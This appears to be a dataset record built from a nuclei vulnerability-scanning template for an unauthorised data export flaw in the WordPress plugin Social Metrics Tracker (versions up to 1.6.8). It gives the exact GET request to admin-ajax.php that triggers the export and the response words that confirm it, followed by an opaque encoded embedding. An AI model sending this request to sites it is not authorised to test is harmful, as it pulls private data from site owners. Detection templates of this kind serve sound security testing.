# Slot: ecdbf1b6f9b19faa
## Domain
security/nuclei/medium

## Invariant
Social Metrics Tracker <= 1.6.8 - Unauthorised Data Export

## Context
tags: wordpress, wp-plugin, wp, unauth, wpscan, vuln
cwe: 
provenance: nuclei-templates/http/vulnerabilities/wordpress/wordpress-social-metrics-tracker.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-admin/admin-ajax.php?page=social-metrics-tracker-export&smt_download_export_file=1']

## Gate
- word part=body values=['Main URL to Post'] cond=or
- status part=body values=[200] cond=or

## Embedding
9OD45xvu//P4Dhn/Agf7/AEIAQAe9g0EChru+/XR+eEHBxkH//UDDv0O9/8F8g8L7QcPBAQgFwspBf0MEQPLBv8T8Pfo9P38CQgcDgAC8xEABvD8A+T+BBUB6usWBPDsAwL3f/QO/fsQ/Ovg/gUJ9wDmEuIADvwT8Pw1Aw8MBQoHEfoO9Qz5/QIAHPv1Bf/28DruCAUA6g/z+QAKCQfhB/n3AB0T0xIVAPP39wYEAPAACwcM+fXuEPf/7vkNJwPw5ewKEPX+/OYJ9AT/8Ab03AH87fXsBPAICAcUFOcH+Zf2ARLw6wP7AyUuDvgFCvoG/AEB+/n85QP8KB7z8PAWANIUCOb7/v/uCQ7xFv758gYL//oVEAH16wf3BgL3A/QO8vUECAH3IQ3v/wDx8/QNEAoLBf4NBvsTBA3w8t0YBarpGw/z8h3g7fD2Dfv1/RDvAwgCBvQ2EfsB/QcR++j9Ew4GDhvtAAb9CAb/CusJ/AgEDvn8DA8bAPT59OwC9v78

## Metadata
- source: marked
- severity: medium
